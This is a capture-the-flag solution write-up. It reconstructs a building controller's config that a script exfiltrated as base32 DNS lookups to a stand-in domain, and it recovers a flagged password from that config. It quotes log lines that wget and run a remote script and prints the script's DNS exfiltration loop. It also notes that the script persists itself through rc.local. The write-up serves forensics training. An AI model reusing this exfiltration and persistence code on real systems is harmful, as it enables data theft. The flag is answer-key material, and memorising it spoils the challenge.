# Shift Change — solution

The Block C controller's leak script tars up its config and sends it out as DNS lookups. It
reboots partway through, its chunk counter restarts at zero, and it resends the chunks since
its last saved checkpoint. Reassemble it, drop the resent chunks, and read the stolen password.

## 1. Find the controller and the odd domain

`station.log` names the actor and the window:

```text
2026-11-12T01:59:13Z WARN  [ssh]  login accepted user=contractor from 10.20.30.55 (maintenance)
2026-11-12T02:01:51Z INFO  [sh]   contractor: wget http://10.20.30.55/u.sh -O /tmp/u.sh
2026-11-12T02:01:52Z INFO  [sh]   contractor: sh /tmp/u.sh
2026-11-12T02:02:16Z ALERT [wdt]  watchdog expired (no station heartbeat 30s), forcing restart
```

The controller is `bms-ctl-c`, `10.20.30.12`. Filter the capture to it and look at its DNS
(Statistics > DNS, or just the query names). Almost everything it looks up is normal — AWS IoT,
`pool.ntp.org` — but there are ~70 lookups under one domain it never otherwise uses:

```text
ip.src == 10.20.30.12 && dns.qry.type == 1 && dns.qry.name contains "bmscloud-sync.net"
```

```text
0000.ijngqojrifmsmu2zsgx5ataabfw77bx6saaea5qh773777777l777772.bmscloud-sync.net
0001.aaaiacaabbqashy53xwxvr4hpnqo62u6qzsuqxknlkrw3z3pqzcigqcg.bmscloud-sync.net
...
```

Keep the A queries (`dns.qry.type == 1`) for reconstruction. Each AAAA query carries the same
chunk as its paired A query.

Format: `<4-hex sequence>.<base32 chunk>.bmscloud-sync.net`. Every name is unique (so the
resolver can't cache it), the labels are high-entropy, and they go out about one per second.
That is DNS exfiltration.

## 2. Read the script

The log says the controller fetched `/u.sh` just before the lookups started. Pull it out of the
capture: **File > Export Objects > HTTP**, save `u.sh` (or follow the TCP stream to port 80 on
`10.20.30.55`). It is short and tells you everything:

```sh
offset=$(load_offset)
size=$(wc -c < $archive)
seq=0

while [ $offset -lt $size ]; do
	lookup $seq "$(encode_chunk $offset)"
	offset=$((offset + chunk_size))
	seq=$((seq + 1))
	if [ $((seq % sync_every)) -eq 0 ]; then
		store_offset $offset
	fi
	sleep 1
done
```

The settings and helpers above the loop fill in the rest: `chunk_size=35`, `sync_every=8`, the
archive is the station config packed with `tar -cjf` (bzip2), and `encode_chunk` base32-encodes
each chunk (unpadded, lowercased) for `lookup` to send as `<4-hex seq>.<chunk>.bmscloud-sync.net`.
`install` copies the script to flash and adds it to `rc.local`, so it runs again after a reboot,
and `store_offset` writes the offset to a file on that same flash. Crucially:

- `seq` always starts at 0, because it lives only in memory.
- `offset` survives a reboot, but it is written to flash **only every 8 chunks**.

## 3. Spot the reboot

Right after sequence `0014` (chunk 20), the lookups stop for ~18 seconds, and the capture shows
the controller booting: a DHCP request, a gratuitous ARP, an NTP sync, and a BACnet I-Am
broadcast. Then the lookups resume — but the sequence starts again at `0000`. (The log's
watchdog line, and the clock jumping to `2020-01-01` until NTP corrects it, confirm the reboot.)

The counter is only unique **within one boot**. There are two sessions:

| Session | Sequences                 | Ends               |
| ------- | ------------------------- | ------------------ |
| boot 1  | `0000`–`0014` (21 chunks) | watchdog reboot    |
| boot 2  | `0000`–`0032` (51 chunks) | transfer completes |

## 4. The overlap

Order each session by its own sequence number (they arrive in order 1s apart, but the sequence
is what tells you a session is complete — contiguous from `0000` — and lines the two boots up).
You get two byte runs. If you concatenate them as-is, `bzip2 -dc` reports a data error and
doesn't recover the password. Merging by sequence number also fails because both boots use
the same sequence numbers for different chunks.

The script explains why it's misassembled. Boot 1 saved its position every 8 chunks. It sent 21
chunks, so its last saved checkpoint was after chunk 16 (position `16 × 35 = 560`). When it
rebooted, it resumed from byte 560 — i.e. it re-sent chunks 16–20 before continuing. So **boot
2's first 5 chunks are byte-for-byte identical to boot 1's last 5.** (`21 mod 8 = 5`.)

Drop those 5 duplicated chunks from the start of boot 2 — you can confirm they're duplicates by
comparing the decoded bytes — then concatenate:

```text
boot1[chunks 0..20]  +  boot2[chunks 5..50]
```

That is a valid bzip2 stream.

## 5. Recover the flag

```sh
python sol/solve.py
```

```text
72 exfil queries in 2 session(s): [21, 51]
recovered 2340 compressed -> 10240 bytes
FLAG: CYBLTZ2026{1tz_4Lw4y5_DNS}
```

Decompress the reassembled stream (`bzip2 -dc`), extract the tar, and read `config/station.xml`:

```xml
<remoteAccess enabled="true" mode="wireguard" peer="vpn.facilities.example:51820">
  <account user="svc_remote" password="CYBLTZ2026{1tz_4Lw4y5_DNS}"/>
```

## Why the obvious approaches fail

- **Sort everything by sequence number globally:** the two boots reuse `0000`–`0014`, so you
  overwrite or interleave different chunks, and the result is not a valid bzip2 stream.
- **Concatenate the two sessions as-is:** the 5-chunk overlap duplicates ~175 bytes in the
  middle of the stream, corrupting the single bzip2 block; `bzip2 -dc` emits nothing and reports
  a CRC/data error, so you can't even grep a partial dump for the flag.
- **Take one session alone:** boot 1 is truncated and boot 2 is missing the header bytes; neither
  decompresses.
